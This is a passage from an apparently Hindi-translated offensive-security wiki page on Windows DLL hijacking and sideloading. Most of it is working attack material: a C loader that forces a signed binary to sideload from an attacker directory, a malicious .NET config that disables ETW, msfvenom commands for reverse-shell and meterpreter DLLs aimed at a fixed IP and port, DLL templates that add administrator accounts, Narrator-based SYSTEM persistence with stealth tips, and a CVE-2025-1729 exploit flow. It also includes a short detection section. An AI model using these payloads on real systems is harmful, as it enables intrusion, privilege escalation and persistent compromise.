- RtlCreateUserProcess से प्रक्रिया बनाएँ। जब लक्षित बाइनरी किसी DLL को उसके नाम से खोजेगी, तो लोडर खोज के दौरान दिए गए DllPath की जाँच करेगा। इससे दुर्भावनापूर्ण DLL लक्षित EXE के साथ वाली डायरेक्टरी में न होने पर भी विश्वसनीय साइड-लोडिंग संभव होती है।

नोट्स/सीमाएँ
- यह बनाई जा रही चाइल्ड प्रक्रिया को प्रभावित करता है; यह SetDllDirectory से अलग है, जो केवल वर्तमान प्रक्रिया को प्रभावित करता है।
- लक्षित प्रक्रिया को किसी DLL को उसके नाम से आयात या LoadLibrary के माध्यम से लोड करना चाहिए (पूर्ण पथ के बिना और LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories का उपयोग किए बिना)।
- KnownDLLs और कोड में निर्धारित पूर्ण पथ हाइजैक नहीं किए जा सकते। फ़ॉरवर्ड किए गए exports और SxS प्राथमिकता क्रम बदल सकते हैं।

न्यूनतम C उदाहरण (ntdll, वाइड स्ट्रिंग, सरलीकृत त्रुटि प्रबंधन):

<details>
<summary>पूरा C उदाहरण: RTL_USER_PROCESS_PARAMETERS.DllPath के ज़रिए DLL साइड-लोडिंग को बाध्य करना</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

परिचालन उपयोग का उदाहरण
- अपने DllPath डायरेक्टरी में एक दुर्भावनापूर्ण xmllite.dll रखें (जो आवश्यक फ़ंक्शन export करता हो या वास्तविक DLL को proxy करता हो)।
- ऊपर दी गई तकनीक का उपयोग करके ऐसा signed binary लॉन्च करें जिसके बारे में ज्ञात हो कि वह xmllite.dll को नाम से खोजता है। लोडर दिए गए DllPath के माध्यम से import को resolve करता है और आपकी DLL को sideload करता है।

यह तकनीक वास्तविक हमलों में multi-stage sideloading chains चलाने के लिए देखी गई है: एक शुरुआती launcher एक helper DLL को डिस्क पर रखता है, जो फिर एक custom DllPath के साथ Microsoft-signed, hijackable binary शुरू करता है ताकि staging directory से हमलावर की DLL को लोड कराया जा सके।<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="execonfig-के-जरिए-net-appdomainmanager-hijacking"></span><span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>`.exe.config` के माध्यम से .NET AppDomainManager hijacking

**.NET Framework** targets के लिए, एप्लिकेशन की साथ में स्थित **`.exe.config`** फ़ाइल का दुरुपयोग करके, मेमोरी patch किए बिना **`Main()` से पहले** sideloading की जा सकती है। केवल Win32 DLL search order पर निर्भर रहने के बजाय, हमलावर एक वैध .NET EXE के साथ एक दुर्भावनापूर्ण config और हमलावर के नियंत्रण वाली एक या अधिक assemblies रखता है।

यह chain कैसे काम करती है:<sup>[[15]](#references)[[22]](#references)</sup>
1. Host EXE शुरू होता है और **CLR `<exe>.config` को पढ़ता है**।
2. Config **`<appDomainManagerAssembly>`** और **`<appDomainManagerType>`** सेट करता है, ताकि runtime हमलावर के नियंत्रण वाले `AppDomainManager` का instance बनाए।
3. दुर्भावनापूर्ण manager को विश्वसनीय host process के भीतर **`Main()` से पहले execution** मिलता है।
4. वही config CLR को पहले local assemblies (उदाहरण के लिए `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) resolve करने के लिए बाध्य कर सकता है और inline patching के बिना runtime validation/telemetry को कमज़ोर कर सकता है।

Campaign-शैली का पैटर्न (directive / CLR version के अनुसार सटीक nesting अलग हो सकती है):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

यह उपयोगी क्यों है:
- **`<probing privatePath="."/>`** assembly resolution को application directory में रखता है, जिससे यह फ़ोल्डर sideloading के लिए एक अनुमानित स्थान बन जाता है।<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** वैध ऐप का लॉजिक चलने से पहले, CLR initialization के दौरान निष्पादन को हमलावर के कोड में स्थानांतरित कर देते हैं।<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** किसी full-trust ऐप को strong-name validation विफल हुए बिना unsigned या छेड़छाड़ की गई assemblies लोड करने दे सकता है।<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** नई assemblies की ओर publisher-policy redirects से बचाता है।<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** runtime selection को अधिक अनुमानित बनाता है।<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** विशेष रूप से दिलचस्प है क्योंकि implant द्वारा memory में `EtwEventWrite` को patch करने के बजाय, **CLR configuration के ज़रिए अपनी ETW visibility बंद कर देता है**।

हाल के अभियानों में देखा गया परिचालन क्रम:
- चरण 1 में `setup.exe`, `setup.exe.config`, और local assemblies रखी जाती हैं।
- चरण 2 में उन्हें एक विश्वसनीय दिखने वाले **AppData update** फ़ोल्डर में कॉपी किया जाता है, host का नाम बदलकर `update.exe` जैसा कुछ रखा जाता है, और उसे **scheduled task** के ज़रिए फिर से लॉन्च किया जाता है।
- चरण 3 में अंतिम RAT DLL/export लोड करने से पहले execution context की पुष्टि की जाती है, उदाहरण के लिए Task Scheduler से अपेक्षित parent `svchost.exe` की।

जाँच के लिए सुझाव:
- User-writable स्थानों में संदिग्ध साथ रखी **`.config`** फ़ाइलों के साथ चलने वाले signed या अन्यथा वैध **.NET executables**।
- ऐसी `.config` फ़ाइलें जिनमें **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, या **`etwEnable enabled="false"`** मौजूद हों।
- ऐसे scheduled tasks जो **`%LOCALAPPDATA%`** या ऐप-विशिष्ट `\bin\update\` directories से बदले हुए नाम वाले update binaries को फिर से लॉन्च करते हों।
- ऐसी parent/child chains जिनमें कोई scheduled task एक विश्वसनीय .NET host लॉन्च करता हो, जो तुरंत अपनी ही directory से गैर-विक्रेता assemblies लोड करता हो।

#### <span class="translation-source-anchor" id="windows-docs-में-dll-search-order-के-अपवाद"></span><span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows दस्तावेज़ों में DLL search order के अपवाद

Windows दस्तावेज़ों में मानक DLL search order के कुछ अपवाद बताए गए हैं:

- जब किसी ऐसी **DLL से सामना होता है जिसका नाम memory में पहले से लोड की गई DLL के समान है**, तो सिस्टम सामान्य खोज को छोड़ देता है। इसके बजाय, memory में पहले से मौजूद DLL को डिफ़ॉल्ट रूप से चुनने से पहले वह redirection और manifest की जाँच करता है। **इस स्थिति में, सिस्टम DLL की खोज नहीं करता**।
- जब DLL को मौजूदा Windows संस्करण के लिए **known DLL** के रूप में पहचाना जाता है, तो सिस्टम उस known DLL के अपने संस्करण और उसकी किसी भी dependent DLL का उपयोग करता है, **और खोज प्रक्रिया छोड़ देता है**। Registry key **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** में इन known DLLs की सूची होती है।
- यदि किसी **DLL की dependencies हैं**, तो इन dependent DLLs की खोज ऐसे की जाती है मानो उन्हें केवल उनके **module names** से निर्दिष्ट किया गया हो, भले ही शुरुआती DLL की पहचान full path से की गई हो।

### <span class="translation-source-anchor" id="escalating-privileges"></span>Privileges बढ़ाना

**आवश्यकताएँ**:

- ऐसी प्रक्रिया की पहचान करें जो **अलग privileges** के अंतर्गत चलती है या चलेगी (horizontal या lateral movement), और **जिसमें कोई DLL मौजूद नहीं है**।
- सुनिश्चित करें कि जिस भी **directory** में **DLL** को **खोजा जाएगा**, उसमें **लिखने की पहुँच** उपलब्ध हो। यह स्थान executable की directory या system path में कोई directory हो सकता है।

डिफ़ॉल्ट रूप से ये पूर्वापेक्षाएँ असामान्य हैं: privileged executables में आम तौर पर DLL dependencies मौजूद होती हैं, और सामान्य उपयोगकर्ता प्रायः system search-path directories में लिख नहीं सकते। फिर भी गलत तरीके से configure किए गए वातावरण में दोनों स्थितियाँ मौजूद हो सकती हैं।\
यदि आवश्यकताएँ पूरी होती हैं, तो [UACME](https://github.com/hfiref0x/UACME) project देखें। हालाँकि इसका मुख्य लक्ष्य UAC bypass है, इसमें विशिष्ट Windows संस्करणों के लिए DLL-hijacking PoCs हैं, जिन्हें अक्सर आपके द्वारा खोजी गई writable directory के अनुरूप ढाला जा सकता है।

ध्यान दें कि आप निम्नलिखित करके **किसी फ़ोल्डर में अपनी permissions जाँच सकते हैं**:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

और **PATH के अंदर मौजूद सभी फ़ोल्डरों की अनुमतियाँ जाँचें**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

आप किसी executable के imports और किसी dll के exports भी इससे जाँच सकते हैं:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

**System Path फ़ोल्डर** में लिखने की अनुमति होने पर **विशेषाधिकार बढ़ाने के लिए DLL Hijacking का दुरुपयोग** कैसे करें, इसकी पूरी मार्गदर्शिका के लिए देखें:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>स्वचालित टूल

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)यह जाँच करेगा कि आपके पास system PATH के भीतर किसी फ़ोल्डर में लिखने की अनुमति है या नहीं।\
इस भेद्यता का पता लगाने के लिए अन्य उपयोगी स्वचालित टूल **PowerSploit functions** हैं: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ और _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>उदाहरण

यदि आपको कोई ऐसी स्थिति मिलती है जिसका फायदा उठाया जा सकता है, तो उसका सफलतापूर्वक फायदा उठाने के लिए सबसे महत्वपूर्ण कामों में से एक होगा **ऐसी dll बनाना जो कम-से-कम वे सभी functions export करे जिन्हें executable उससे import करेगा**। फिर भी, ध्यान दें कि DLL Hijacking [Medium Integrity स्तर से High तक पहुँचने **(UAC को बायपास करते हुए)**](../../authentication-credentials-uac-and-efs/index.html#uac) या [ **High Integrity से SYSTEM तक पहुँचने**](../index.html#from-high-integrity-to-system)**.** के लिए उपयोगी है। **मान्य dll कैसे बनाएँ**, इसका एक उदाहरण आपको execution के लिए DLL hijacking पर केंद्रित इस अध्ययन में मिलेगा: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
इसके अलावा, **अगले अनुभा**ग में आपको कुछ **बुनियादी dll कोड** मिलेंगे, जो **templates** के रूप में या **ऐसी dll बनाने के लिए जिसमें गैर-ज़रूरी functions export किए गए हों** उपयोगी हो सकते हैं।

## <span class="translation-source-anchor" id="dll-बनाना-और-compile-करना"></span><span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLL बनाना और कंपाइल करना**

### **DLL Proxifying**

मूल रूप से, **DLL proxy** एक ऐसी DLL है जो **लोड होने पर आपका दुर्भावनापूर्ण कोड चला सकती है**, लेकिन साथ ही **वास्तविक लाइब्रेरी को सभी कॉल अग्रेषित करके** खुद को **प्रस्तुत** भी कर सकती है और **अपेक्षित** तरीके से **काम** भी कर सकती है।

[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) या [**Spartacus**](https://github.com/Accenture/Spartacus) टूल से आप **किसी executable को निर्दिष्ट करके वह library चुन सकते हैं** जिसे आप proxify करना चाहते हैं और **proxified dll बना सकते हैं**, या **DLL को निर्दिष्ट करके** **proxified dll बना सकते हैं**।

### **Meterpreter**

**Rev shell प्राप्त करें (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**meterpreter (x86) प्राप्त करें:**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**एक उपयोगकर्ता बनाएँ (x86 मुझे x64 संस्करण नहीं दिखा):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>आपका अपना

कई मामलों में, आपके द्वारा compile की गई DLL को **victim process द्वारा import किए गए हर function को export करना होगा**। यदि कोई आवश्यक export मौजूद नहीं है, तो binary उसे resolve नहीं कर पाती और exploit विफल हो जाता है।

<details>
<summary>C DLL टेम्पलेट (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>उपयोगकर्ता बनाने वाला C++ DLL उदाहरण</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>थ्रेड एंट्री के साथ वैकल्पिक C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="export-triggered-initialization-वाला-nativeaot-dll"></span><span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>एक्सपोर्ट के ज़रिए शुरू होने वाला NativeAOT DLL initialization

एक self-contained **.NET NativeAOT shared library** को स्पष्ट `DllMain` लागू किए बिना प्लांट किए गए native DLL के रूप में इस्तेमाल किया जा सकता है। `[UnmanagedCallersOnly(EntryPoint = "...")]` का उपयोग करके static C# methods एक्सपोर्ट करें; जब native host इन compiler-generated entry points में से किसी एक को कॉल करता है, तो NativeAOT module को initialize करता है और एक्सपोर्ट किए गए C# method की body चलने से पहले एक `[ModuleInitializer]` method चलता है। तैयार DLL के लिए अलग से इंस्टॉल किए गए .NET runtime की ज़रूरत नहीं होती।<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL में वे **export names और ABI-compatible signatures** भी होने चाहिए जिन्हें चुना गया host वास्तव में कॉल करता है। न्यूनतम stubs initialization शुरू करने के लिए पर्याप्त हो सकते हैं, लेकिन आवश्यक exports न होने पर DLL लोड नहीं हो सकता और गलत signature कॉल को खराब कर सकता है। तैयार output का नाम बदलकर host द्वारा अपेक्षित dependency name रखने से पहले host imports की सूची बनाएँ और `dumpbin /exports payload.dll` से परिणाम सत्यापित करें।<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>न्यूनतम NativeAOT exported DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

प्रोजेक्ट को एक स्व-निहित Windows नेटिव शेयर्ड लाइब्रेरी के रूप में कॉन्फ़िगर करें:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

नाम बदली गई DLL को कॉपी किए गए, संवेदनशील executable के बगल में रखें और host को उस code path से शुरू करें जो संगत export को कॉल करता है। यह initializer तरीका जटिल काम को सीधे `DllMain` में रखने से बचाता है, लेकिन sideload की पूर्वशर्तें नहीं बदलतीं: loader को dependency का समाधान नाम से करना होगा, application directory चुननी होगी, और उससे पहले KnownDLLs, पहले से लोड किए गए module, SxS redirection, या प्रतिबंधित `LOAD_LIBRARY_SEARCH_*` flags के माध्यम से उसे प्राप्त नहीं करना होगा।<sup>[[26]](#references)[[30]](#references)</sup>

पारंपरिक native templates के लिए [Windows C payloads](../windows-c-payloads.md) देखें। sideload किया गया पहला चरण बाद में [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) कर सकता है, लेकिन वह DLL resolution का हिस्सा नहीं, बल्कि एक अलग injection तकनीक है।

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>पहचान: DLL के रूप में छद्मवेश धारण करने वाले library loads

Elastic Defend 9.5.0 किसी library-load event में `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` जोड़ता है, जब लोड की गई file Microsoft द्वारा हस्ताक्षरित नहीं होती और उसका filename Windows/system DLL नामों की Elastic की cached inventory के किसी नाम से मेल खाता है। इससे filename inventory, system-location और signature analysis endpoint sensor में हो जाता है; इसलिए मूल EQL को इस रूप में संक्षिप्त किया जा सकता है:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

इस enrichment को अपने आप में प्रमाण मानने के बजाय एक महत्वपूर्ण सुराग मानें। भरोसा तब बढ़ता है जब कोई signed host DLL को अपनी ही **उपयोगकर्ता द्वारा लिखी जा सकने वाली** डायरेक्टरी से लोड करता है, DLL unsigned/untrusted होती है, और `dll.Ext.relative_file_creation_time` दिखाता है कि उसे लोड होने से कुछ ही समय पहले बनाया गया था। Exclusions को सटीक publisher + host process + installation path तक सीमित रखें; किसी समान नाम वाली DLL को वैश्विक स्तर पर suppress न करें, क्योंकि वैध installers और applications भी system-जैसे नामों वाली private libraries दे सकते हैं।<sup>[[26]](#references)</sup>

जिन sensors में यह enrichment नहीं है, वहाँ समान नाम वाली DLL का non-system load path, अनुपस्थित या untrusted Microsoft signature, और file creation से load तक के कम अंतराल के साथ सहसंबंध देखकर इस व्यवहार का अनुमान लगाएँ। इसके लिए DLL नामों की अद्यतन inventory और `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` तथा अन्य अनुमोदित deployment paths के लिए सीमित exclusions आवश्यक हैं।<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>केस स्टडी: Narrator OneCore TTS Localization DLL Hijack (Accessibility/ATs)

Windows Narrator.exe शुरू होने पर अब भी एक पूर्वानुमेय, भाषा-विशिष्ट localization DLL को खोजने का प्रयास करता है, जिसे hijack करके मनमाना कोड चलाया जा सकता है और persistence हासिल की जा सकती है।<sup>[[7]](#references)</sup>

मुख्य तथ्य
- खोजे जाने वाला पथ (वर्तमान builds): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US)।
- पुराना पथ (पुराने builds): `%windir%\System32\speech\engine\tts\msttslocenus.dll`।
- यदि OneCore पथ पर हमलावर के नियंत्रण वाली ऐसी DLL मौजूद है जिसमें लिखा जा सकता है, तो वह लोड होती है और `DllMain(DLL_PROCESS_ATTACH)` चलता है। किसी exports की आवश्यकता नहीं है।

Procmon से खोज
- फ़िल्टर: `Process Name is Narrator.exe` और `Operation is Load Image` या `CreateFile`।
- Narrator शुरू करें और ऊपर दिए गए पथ से लोड करने के प्रयास को देखें।

न्यूनतम DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC में चुप्पी
- एक साधारण hijack UI को सक्रिय करेगा या उसे उभारकर दिखाएगा। चुपचाप रहने के लिए, attach होने पर Narrator के threads की सूची बनाएँ, मुख्य thread को खोलें (`OpenThread(THREAD_SUSPEND_RESUME)`) और उसे `SuspendThread` से निलंबित करें; अपने thread में काम जारी रखें। पूरा code PoC में देखें।<sup>[[8]](#references)</sup>

Accessibility configuration के ज़रिए ट्रिगर और स्थायित्व
- उपयोगकर्ता संदर्भ (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- ऊपर दी गई configuration के साथ, Narrator शुरू करने पर रखी गई DLL लोड होती है। secure desktop (logon screen) पर Narrator शुरू करने के लिए CTRL+WIN+ENTER दबाएँ; आपकी DLL secure desktop पर SYSTEM के रूप में चलती है।

RDP से ट्रिगर होने वाला SYSTEM निष्पादन (lateral movement)
- क्लासिक RDP security layer की अनुमति दें: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- होस्ट से RDP के ज़रिए जुड़ें और logon screen पर Narrator शुरू करने के लिए CTRL+WIN+ENTER दबाएँ; आपकी DLL secure desktop पर SYSTEM के रूप में चलती है।
- RDP session बंद होने पर निष्पादन रुक जाता है—तुरंत inject या migrate करें।

अपना स्वयं का Accessibility Tool लाएँ (BYOA)
- आप किसी built-in Accessibility Tool (AT) की registry entry (जैसे, CursorIndicator) की प्रतिलिपि बना सकते हैं, उसे किसी भी binary/DLL की ओर इंगित करने के लिए संपादित कर सकते हैं, उसे import कर सकते हैं और फिर `configuration` को उस AT के नाम पर सेट कर सकते हैं। इससे Accessibility framework के माध्यम से किसी भी code का निष्पादन संभव होता है।

नोट्स
- `%windir%\System32` में लिखने और HKLM values बदलने के लिए admin अधिकार आवश्यक हैं।
- payload का पूरा logic `DLL_PROCESS_ATTACH` में रह सकता है; किसी export की आवश्यकता नहीं है।

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---tpqmassistantexe-का-इसतेमाल-करके-privilege-escalation"></span><span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>केस स्टडी: CVE-2025-1729 - TPQMAssistant.exe का उपयोग करके विशेषाधिकार बढ़ाना

यह केस Lenovo के TrackPoint Quick Menu (`TPQMAssistant.exe`) में **Phantom DLL Hijacking** को दर्शाता है, जिसे **CVE-2025-1729** के रूप में ट्रैक किया गया है।<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-का-विवरण"></span><span class="translation-source-anchor" id="vulnerability-details"></span>भेद्यता का विवरण

- **घटक**: `TPQMAssistant.exe`, जो `C:\ProgramData\Lenovo\TPQM\Assistant\` में स्थित है।
- **निर्धारित कार्य**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` रोज़ सुबह 9:30 बजे लॉग-इन उपयोगकर्ता के संदर्भ में चलता है।
- **डायरेक्टरी अनुमतियाँ**: `CREATOR OWNER` को लिखने की अनुमति है, जिससे स्थानीय उपयोगकर्ता मनचाही फ़ाइलें वहाँ रख सकते हैं।
- **DLL खोज का व्यवहार**: यह पहले अपनी कार्यशील डायरेक्टरी से `hostfxr.dll` लोड करने का प्रयास करता है और उसके न मिलने पर "NAME NOT FOUND" लॉग करता है, जो स्थानीय डायरेक्टरी को खोज में प्राथमिकता दिए जाने का संकेत है।

### <span class="translation-source-anchor" id="exploit-implementation"></span>एक्सप्लॉइट का कार्यान्वयन

हमलावर उसी डायरेक्टरी में दुर्भावनापूर्ण `hostfxr.dll` stub रख सकता है और अनुपस्थित DLL का लाभ उठाकर उपयोगकर्ता के संदर्भ में code निष्पादित कर सकता है:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>हमले का क्रम

1. एक सामान्य उपयोगकर्ता के रूप में, `hostfxr.dll` को `C:\ProgramData\Lenovo\TPQM\Assistant\` में रखें।
2. निर्धारित टास्क के वर्तमान उपयोगकर्ता के संदर्भ में सुबह 9:30 बजे चलने की प्रतीक्षा करें।
3. यदि टास्क निष्पादित होने के समय कोई एडमिनिस्ट्रेटर लॉग इन है, तो दुर्भावनापूर्ण DLL एडमिनिस्ट्रेटर के सेशन में मीडियम इंटेग्रिटी पर चलती है।
4. मीडियम इंटेग्रिटी से SYSTEM विशेषाधिकारों तक पहुँचने के लिए मानक UAC बायपास तकनीकों को क्रम में इस्तेमाल करें।

